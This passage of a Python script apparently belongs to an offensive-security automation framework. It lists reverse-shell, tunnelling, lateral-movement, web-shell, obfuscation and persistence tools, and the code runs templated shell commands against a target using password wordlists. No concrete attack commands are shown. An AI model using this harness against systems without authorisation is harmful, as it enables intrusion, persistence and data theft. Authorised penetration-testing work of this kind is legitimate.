      "binary": "shc"
    },
    {
      "name": "7z",
      "binary": "7z"
    },
    {
      "name": "zip",
      "binary": "zip"
    },
    {
      "name": "pyarmor",
      "binary": "pyarmor"
    },
    {
      "name": "yara",
      "binary": "yara"
    },
    {
      "name": "b2sum",
      "binary": "b2sum"
    },
    {
      "name": "nm",
      "binary": "nm"
    },
    {
      "name": "ltrace",
      "binary": "ltrace"
    },
    {
      "name": "strace",
      "binary": "strace"
    },
    {
      "name": "checksec",
      "binary": "checksec"
    },
    {
      "name": "rabin2",
      "binary": "rabin2"
    },
    {
      "name": "ncat",
      "binary": "ncat"
    },
    {
      "name": "socat",
      "binary": "socat"
    },
    {
      "name": "pwncat-cs",
      "binary": "pwncat-cs"
    },
    {
      "name": "ss",
      "binary": "ss"
    },
    {
      "name": "ssdeep",
      "binary": "ssdeep"
    },
    {
      "name": "clamscan",
      "binary": "clamscan"
    },
    {
      "name": "php",
      "binary": "php"
    },
    {
      "name": "wget",
      "binary": "wget"
    },
    {
      "name": "swaks",
      "binary": "swaks"
    },
    {
      "name": "sendemail",
      "binary": "sendemail"
    },
    {
      "name": "mpack",
      "binary": "mpack"
    },
    {
      "name": "nc",
      "binary": "nc"
    },
    {
      "name": "md5sum",
      "binary": "md5sum"
    },
    {
      "name": "du",
      "binary": "du"
    },
    {
      "name": "nmap",
      "binary": "nmap"
    },
    {
      "name": "nxc",
      "binary": "nxc"
    },
    {
      "name": "reg.py",
      "binary": "reg.py"
    },
    {
      "name": "wmiexec.py",
      "binary": "wmiexec.py"
    },
    {
      "name": "evil-winrm",
      "binary": "evil-winrm"
    },
    {
      "name": "crackmapexec",
      "binary": "crackmapexec"
    },
    {
      "name": "systemctl",
      "binary": "systemctl"
    },
    {
      "name": "crontab",
      "binary": "crontab"
    },
    {
      "name": "systemd-run",
      "binary": "systemd-run"
    },
    {
      "name": "at",
      "binary": "at"
    },
    {
      "name": "chmod",
      "binary": "chmod"
    },
    {
      "name": "cp",
      "binary": "cp"
    },
    {
      "name": "journalctl",
      "binary": "journalctl"
    },
    {
      "name": "ps",
      "binary": "ps"
    },
    {
      "name": "weevely",
      "binary": "weevely"
    },
    {
      "name": "nuclei",
      "binary": "nuclei"
    },
    {
      "name": "httpx-pd",
      "binary": "httpx-pd"
    },
    {
      "name": "katana",
      "binary": "katana"
    },
    {
      "name": "dnscat2",
      "binary": "dnscat2"
    },
    {
      "name": "iodined",
      "binary": "iodined"
    },
    {
      "name": "dig",
      "binary": "dig"
    },
    {
      "name": "tcpdump",
      "binary": "tcpdump"
    },
    {
      "name": "tshark",
      "binary": "tshark"
    },
    {
      "name": "nslookup",
      "binary": "nslookup"
    },
    {
      "name": "scp",
      "binary": "scp"
    },
    {
      "name": "smbserver.py",
      "binary": "smbserver.py"
    },
    {
      "name": "smbclient",
      "binary": "smbclient"
    },
    {
      "name": "gpg",
      "binary": "gpg"
    }
  ]
}
''')

TIMEOUTS = {"short": 120, "normal": 600, "long": 1800, "crawl": 1200}

WORDLIST_PATHS = {
    "passwords": ["/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt", "/usr/share/wordlists/rockyou.txt"],
    "users": ["/usr/share/seclists/Usernames/top-usernames-shortlist.txt"],
    "web": ["/usr/share/seclists/Discovery/Web-Content/common.txt"],
    "dirs": ["/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt", "/usr/share/wordlists/dirb/common.txt"],
}


def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())


def slug(s):
    return re.sub(r"[^a-zA-Z0-9._-]+", "_", str(s)).strip("_") or "run"


def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v:
        return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))


def payload_name(cap_id, action, target, ext):
    ts = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
    base = "__".join([slug(cap_id), slug(action), slug(target or "notarget"), ts])
    ext = (ext or "bin").lstrip(".")
    return base + "." + ext


def save_payload(src_path, cap_id, action, target, ext=None):
    os.makedirs(payload_dir(), exist_ok=True)
    if not ext:
        ext = os.path.splitext(src_path)[1].lstrip(".") or "bin"
    name = payload_name(cap_id, action, target, ext)
    dst = os.path.join(payload_dir(), name)
    shutil.copy2(src_path, dst)
    return dst


def resolve_wordlist(key, run_dir):
    for p in WORDLIST_PATHS.get(key, []):
        if os.path.exists(p):
            return p
    fallback = os.path.join(run_dir, "fallback-%s.txt" % key)
    items = ["admin", "test", "password", "123456"]
    with open(fallback, "w", encoding="utf-8") as f:
        f.write("\n".join(items) + "\n")
    return fallback


def split_target(target):
    t = (target or "").strip()
    u = t
    if "://" not in u:
        u = "http://" + u
    p = urllib.parse.urlsplit(u)
    host = p.hostname or t.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]
    scheme = p.scheme or "http"
    port = p.port or (443 if scheme == "https" else 80)
    return {
        "target": t,
        "url": t if "://" in t else "%s://%s" % (scheme, host),
        "host": host,
        "domain": host,
        "scheme": scheme,
        "port": str(port),
        "root": "%s://%s" % (scheme, host),
        "base": "%s://%s:%s" % (scheme, host, port),
    }


class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs = dict(inputs or {})
        self.run_dir = run_dir
        self.vars = split_target(target)
        self.vars.update({k: str(v) for k, v in self.inputs.items() if v is not None})
        self.vars.setdefault("outdir", run_dir)
        self.vars.setdefault("run_dir", run_dir)
        self.vars.setdefault("payload_dir", payload_dir())
        os.makedirs(run_dir, exist_ok=True)

    def get(self, key, default=""):
        if key in self.vars and self.vars[key] not in (None, ""):
            return str(self.vars[key])
        if key in self.inputs and self.inputs[key] not in (None, ""):
            return str(self.inputs[key])
        env = os.environ.get("E84N_" + key.upper())
        if env:
            return env
        return default

    def resolve(self, s):
        if s is None:
            return ""
        out = str(s)

        def repl(m):
            k = m.group(1)
            if k.startswith("wl:"):
                return resolve_wordlist(k.split(":", 1)[1], self.run_dir)
            return self.get(k, "{" + k + "}")

        return re.sub(r"\{([^{}]+)\}", repl, out)


def ensure_parent(path):
    d = os.path.dirname(path)
    if d:
        os.makedirs(d, exist_ok=True)


def run_cmd(cmd, timeout, run_dir):
    p = subprocess.run(
        cmd,
        shell=True,
        cwd=run_dir,
        text=True,
        capture_output=True,
        timeout=timeout,
    )
    return p.returncode, p.stdout or "", p.stderr or ""


def run_op(ctx, capdef, opdef):
    out = os.path.join(ctx.run_dir, opdef.get("out_file") or (slug(capdef["id"] + "_" + opdef["name"]) + ".txt"))
    tmp = out + ".tmp"
    raw = out + ".raw"
    ensure_parent(out)
    ensure_parent(tmp)
    for p in (tmp, raw):
        if os.path.exists(p):
            os.remove(p)
    failures = []
    steps = opdef.get("steps", [])
    if not steps:
        cmd = " ".join([opdef.get("binary", "python3")] + [str(a) for a in opdef.get("args", [])])
        steps = [{"name": opdef.get("binary", "python3"), "cmd": cmd}]
    for i, step in enumerate(steps, 1):
        if isinstance(step, dict):
            binary = step.get("name") or opdef.get("binary", "python3")
            cmd = step.get("cmd") or ""
        elif isinstance(step, (list, tuple)) and len(step) >= 2:
            binary = str(step[0])
            cmd = str(step[1])
        else:
            binary = opdef.get("binary", "python3")
            cmd = str(step)
        rendered = ctx.resolve(cmd).replace("{out}", out).replace("{tmp}", tmp).replace("{raw}", raw).replace("{outdir}", ctx.run_dir)
        with open(raw, "a", encoding="utf-8") as rf:
            rf.write("### PROVIDER: %s\n" % binary)
            rf.write("### CMD: %s\n" % rendered)
        if shutil.which(binary) is None and binary not in ("bash", "sh", "python3", "printf"):
            with open(raw, "a", encoding="utf-8") as rf:
                rf.write("### END PROVIDER: %s (exit=127 missing)\n\n" % binary)
            failures.append("%s:missing" % binary)
            continue
        timeout = int(opdef.get("timeout", 600) or 600)
        t0 = time.time()
        try:
            rc, stdout, stderr = run_cmd(rendered, timeout, ctx.run_dir)
        except subprocess.TimeoutExpired as exc:
            rc = 124
            stdout = exc.stdout or ""
            stderr = (exc.stderr or "") + "\nTIMEOUT"
        except Exception as exc:
            rc = 1
            stdout = ""
            stderr = "ERROR %s" % exc
        elapsed = round(time.time() - t0, 3)
        with open(raw, "a", encoding="utf-8") as rf:
            if stdout:
                rf.write(stdout if stdout.endswith("\n") else stdout + "\n")
            if stderr:
                rf.write(stderr if stderr.endswith("\n") else stderr + "\n")
            rf.write("### END PROVIDER: %s (exit=%s elapsed=%ss)\n\n" % (binary, rc, elapsed))
        if rc not in (0,):
            failures.append("%s:exit%s" % (binary, rc))

    final = tmp if os.path.exists(tmp) and os.path.getsize(tmp) > 0 else raw
    if os.path.exists(final):
        shutil.copyfile(final, out)
    else:
        with open(out, "w", encoding="utf-8") as f:
            f.write("empty_reason: no output\n")
    if os.path.exists(tmp):
        os.remove(tmp)
    lines = []
    with open(out, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.rstrip("\n")
            if line:
                lines.append(line)
    digest = hashlib.sha256(("\n".join(lines)).encode("utf-8", errors="ignore")).hexdigest()
    meta = {
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": ctx.get("target") or ctx.get("url"),
        "out_file": out,
        "raw_file": raw,
        "sha256": digest,
        "findings": len(lines),
        "failures": failures,
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(out + ".meta.json", "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    print("\n".join(lines[:200]) if lines else "empty_reason: no findings for %s:%s" % (capdef["id"], opdef["name"]))
    print("\n[out_file] %s" % out)
    print("[sha256] %s" % digest)
    print("[findings] %s" % len(lines))
    if failures:
        print("[provider_failures] %s" % ",".join(failures))
    return 0 if (lines or not failures) else 2


def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
    return m

def manifest():
    return MANIFEST


def parse_argv(argv):
    out = {}
    i = 0
    while i < len(argv):
        a = argv[i]
        if a.startswith("--"):
            k = a[2:]
            if "=" in k:
                k, v = k.split("=", 1)
                out[k] = v
                i += 1
                continue
            if i + 1 < len(argv) and not argv[i + 1].startswith("--"):
                out[k] = argv[i + 1]
                i += 2
            else:
                out[k] = "true"
                i += 1
            continue
        i += 1
    return out


def find_cap(cid):
    caps = MANIFEST.get("capabilities", [])
    for c in caps:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    for c in caps:
        if norm(cid) in norm(c["id"]):
            return c
    raise SystemExit("unknown capability: %s" % cid)


def find_op(capdef, name):
    for o in capdef.get("operations", []):
        if o["name"] == name or norm(o["name"]) == norm(name):
            return o
    for o in capdef.get("operations", []):
        if norm(name) in norm(o["name"]) or norm(o["name"]) in norm(name):
            return o
    raise SystemExit("unknown action: %s for %s" % (name, capdef["id"]))


def main():
    args = parse_argv(sys.argv[1:])
    if "manifest" in args:
        print(json.dumps(_normalize_manifest(manifest()), indent=2))
        return 0
    if "run" not in args:
        print("usage: payload.py --manifest | --run --capability <id> --action <name> --target <value>")
        return 1
    cap_id = args.get("capability")
    action = args.get("action")
    target = args.get("target", "")
    if not cap_id or not action:
        raise SystemExit("--run requires --capability and --action")
    capdef = find_cap(cap_id)
    opdef = find_op(capdef, action)
    inputs = {}
    for k, v in args.items():
        if k in ("run", "capability", "action", "manifest"):
            continue
        inputs[k] = v
    if not target and "url" in inputs:
        target = inputs["url"]
    if not target and "host" in inputs:
        target = inputs["host"]
    run_dir = args.get("outdir") or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "payload-%s" % slug(capdef["id"]))
    run_dir = os.path.abspath(run_dir)
    ctx = Ctx(target, inputs, run_dir)
    meta = {
        "phase": PHASE["id"],
        "version": VERSION,
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": target,
        "inputs": inputs,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    code = run_op(ctx, capdef, opdef)
    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    return code


if __name__ == "__main__":
    sys.exit(main())
